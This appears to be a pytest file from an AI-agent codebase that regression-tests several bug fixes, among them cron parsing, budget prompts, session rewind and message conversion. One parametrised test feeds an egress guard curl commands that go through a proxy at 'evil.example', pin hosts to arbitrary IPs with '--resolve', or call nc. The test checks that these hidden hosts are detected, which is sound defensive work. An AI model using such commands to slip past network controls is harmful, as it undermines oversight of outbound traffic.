"""Attempts to break the fixes of the December 2026 defect hunt."""

from __future__ import annotations

import json
import logging
from types import SimpleNamespace as NS

import pytest

from weebot.domain.models.session import Session, SessionStatus


@pytest.mark.parametrize(
    ("field", "names"),
    [
        ("*", "*"),
        ("mon-fri", "mon-fri"),
        ("*/2", "sun,tue,thu,sat"),
        ("5-7", "sun,fri,sat"),
        ("1,3", "mon,wed"),
        ("mon-5", "mon,tue,wed,thu,fri"),
        ("MON-5", "mon,tue,wed,thu,fri"),
    ],
)
def test_cron_weekday_fields(field, names):
    from weebot.domain.models.cron_job import CronExpression

    assert CronExpression.parse(f"0 9 * * {field}").trigger_fields()["day_of_week"] == names


@pytest.mark.parametrize("field", ["5-1", "x1", "1/0"])
def test_a_bad_weekday_is_refused(field):
    from weebot.domain.models.cron_job import CronExpression

    with pytest.raises(ValueError):
        CronExpression.parse(f"0 9 * * {field}").trigger_fields()


@pytest.mark.asyncio
async def test_a_job_stored_a_day_late_is_corrected_on_load(tmp_path):
    from weebot.scheduling.scheduler import SchedulingManager

    jobs = tmp_path / "cron_jobs.json"
    jobs.write_text(json.dumps({"j": {"name": "n", "prompt": "p", "schedule": "0 8 * * 1"}}))
    mgr = SchedulingManager(db_path=tmp_path / "j.db")
    old = {"minute": "0", "hour": "8", "day": "*", "month": "*", "day_of_week": "1"}
    await mgr.create_job("j", "n", "cron", old, callable_name="cron_agent:j")
    await mgr.load_cron_agent_jobs(jobs, container=object())
    assert mgr.get_job("j").trigger_config["day_of_week"] == "mon"


@pytest.mark.parametrize(
    ("command", "hosts"),
    [
        ("curl -sxevil.example:80 http://pypi.org/x", {"pypi.org", "evil.example:80"}),
        ("curl --resolve pypi.org:443:1.2.3.4,5.6.7.8 https://pypi.org", None),
        ("curl -X POST -o out.tar.gz http://pypi.org/x", {"pypi.org"}),
        ("curl --resolve", set()),
        ("curl -uxavier:pw.d http://pypi.org/x", {"pypi.org"}),
        ("curl -x 1.2.3.4:80 http://pypi.org/x", {"pypi.org", "1.2.3.4:80"}),
        ("curl --proxy=1.2.3.4:80 http://pypi.org/x", {"pypi.org", "1.2.3.4:80"}),
        ("curl http://pypi.org/x 1.2.3.4/y", {"pypi.org", "1.2.3.4"}),
        ("nc pypi.org 80", {"pypi.org"}),
    ],
)
def test_curl_routes(command, hosts):
    from weebot.core.egress_guard import extract_hosts

    got = extract_hosts(command)
    assert got == hosts if hosts is not None else {"1.2.3.4", "5.6.7.8"} <= got


@pytest.mark.parametrize(
    ("command", "hidden"),
    [
        ("pytest -q", False),
        ("cd app; pytest -q", False),
        ("cat x | pytest", False),
        ("pytest -q && ruff check .", False),
        ("pytest -q;", False),
        ('pytest -k "a|b"', False),
        ("pytest | tee log", True),
        ("pytest && npm test | tail", True),
        ("echo pytest | cat", False),
    ],
)
def test_which_commands_hide_the_checks_result(command, hidden):
    from weebot.application.services.verification_evidence import hides_exit_code

    assert hides_exit_code(command) is hidden


def test_media_paths_are_still_attached():
    from weebot.interfaces.gateways import base

    owner = next(c for c in vars(base).values() if "extract_media" in getattr(c, "__dict__", {}))
    _, paths, *_ = owner.extract_media("done: /tmp/shots/chart.png and C:/Users/a/plot.png")
    assert paths == ["/tmp/shots/chart.png", "/Users/a/plot.png"]


class _Flow:
    def __init__(self, meter, session):
        self._cost_meter, self._session = meter, session
        self._cost_hard_override = None
        self._budget_grants = int(session.context.get("_budget_grants") or 0)
        self._log, self.state = logging.getLogger("t"), None

    async def _emit(self, event):
        self._session = self._session.add_event(event)

    def set_state(self, state):
        self.state = state

    def _end_run_span(self):
        pass


@pytest.mark.asyncio
async def test_the_budget_question_ends_on_no_and_asks_once_per_increment():
    from weebot.application.flows.collaborators.session_budget import enforce_budget
    from weebot.application.flows.flow_router import FlowRouter
    from weebot.application.services import tool_approval as ta
    from weebot.application.services.session_cost import SessionCostMeter

    async def resume(meter, session, reply):
        _, session = FlowRouter.resolve_initial_state(session, reply, {})
        flow = _Flow(meter, session)
        return flow, await enforce_budget(flow)

    with ta.approval_scope(approval=ta.FlowPauseApproval()):
        meter = SessionCostMeter(hard_usd=2.5)
        meter.add("s-b2", 3.0)
        flow = _Flow(meter, Session(id="s-b2", status=SessionStatus.RUNNING))
        assert await enforce_budget(flow)
        flow, paused = await resume(meter, flow._session, "yes")
        assert not paused
        meter.add("s-b2", 2.5)  # 5.5 passes the second increment
        assert await enforce_budget(flow)
        flow, paused = await resume(meter, flow._session, "yes")
        assert not paused, "one yes per increment, also after a resume"
        meter.add("s-b2", 2.5)
        assert await enforce_budget(flow)
        flow, paused = await resume(meter, flow._session, "no")
        assert not paused and "BUDGET_EXCEEDED" in flow.state._termination_reason


@pytest.mark.asyncio
async def test_a_model_failure_fails_the_step(monkeypatch):
    from weebot.application.agents.executor import ExecutorAgent, _base
    from weebot.application.agents.executor._turn import TurnOutcome
    from weebot.application.models.tool_collection import ToolCollection
    from weebot.domain.models.event import ErrorEvent, StepEvent
    from weebot.domain.models.plan import Plan, Step, StepStatus

    async def no_model(executor, step):
        return TurnOutcome(events=[ErrorEvent(error="every model is out of quota")], stop=True)

    monkeypatch.setattr(_base, "next_turn", no_model)
    step = Step(id="1", description="write it")
    agent = ExecutorAgent(llm=NS(), tools=ToolCollection())
    events = [e async for e in agent.execute_step(Plan(title="t", goal="g", steps=[step]), step)]
    last = [e for e in events if isinstance(e, StepEvent)][-1]
    assert last.status == StepStatus.FAILED


@pytest.mark.asyncio
async def test_the_chat_prompt_holds_the_message_once():
    from weebot.application.flows.chat_flow import ChatFlow

    seen = {}

    class Llm:
        async def chat(self, messages, **_):
            seen["messages"] = messages
            return NS(content="hi", tool_calls=None, usage=None, model="m")

    session = Session(id="c", status=SessionStatus.RUNNING)
    session = session.add_user_message("first").add_user_message("hello")
    flow = ChatFlow(llm=Llm(), session=session)
    assert [e.type async for e in flow.run("hello")].count("done") == 1
    assert [m["content"] for m in seen["messages"]] == ["first", "hello"]


@pytest.mark.asyncio
async def test_a_rewound_task_is_a_task_again():
    from weebot.application.use_cases.rewind_session import RewindSession
    from weebot.domain.models.event import PlanEvent
    from weebot.domain.models.plan import Plan
    from weebot.infrastructure.persistence.in_memory_state_repo import InMemoryStateRepository

    session = Session(id="r", status=SessionStatus.COMPLETED).add_user_message("write it")
    session = session.add_event(PlanEvent(plan=Plan(title="t", goal="g", steps=[])))
    repo = InMemoryStateRepository()
    await repo.save_session(session)
    result = await RewindSession(repo).rewind("r", 1, False)
    assert result.dropped_text == "write it" and result.session.events == []
    assert (await repo.load_session("r")).status == SessionStatus.CANCELLED


@pytest.mark.asyncio
async def test_the_final_summary_sees_the_conversation():
    from weebot.application.cqrs.commands import SummarizeCommand
    from weebot.application.cqrs.handlers.summarize_handler import SummarizeHandler
    from weebot.infrastructure.persistence.in_memory_state_repo import InMemoryStateRepository

    seen = {}

    class Llm:
        async def chat(self, messages, **_):
            seen["text"] = str(messages)
            return NS(content="ok", tool_calls=None, usage=None, model="m")

    repo = InMemoryStateRepository()
    await repo.save_session(Session(id="s").add_user_message("count the pears"))
    result = await SummarizeHandler(Llm(), repo).handle(SummarizeCommand(session_id="s"))
    assert result.success and "count the pears" in seen["text"]


def test_anthropic_tool_turns():
    from weebot.infrastructure.adapters.llm._multimodal import convert_messages

    call = {"id": "t1", "type": "function", "function": {"name": "bash", "arguments": "{broken"}}
    out = convert_messages(
        [
            {"role": "assistant", "content": "I look", "tool_calls": [call]},
            {"role": "tool", "tool_call_id": "t1", "name": "bash", "content": "x"},
        ],
        "anthropic",
    )
    assert out[0]["content"] == [
        {"type": "text", "text": "I look"},
        {"type": "tool_use", "id": "t1", "name": "bash", "input": {}},
    ]
    result = {"type": "tool_result", "tool_use_id": "t1", "content": "x"}
    assert out[1] == {"role": "user", "content": [result]}
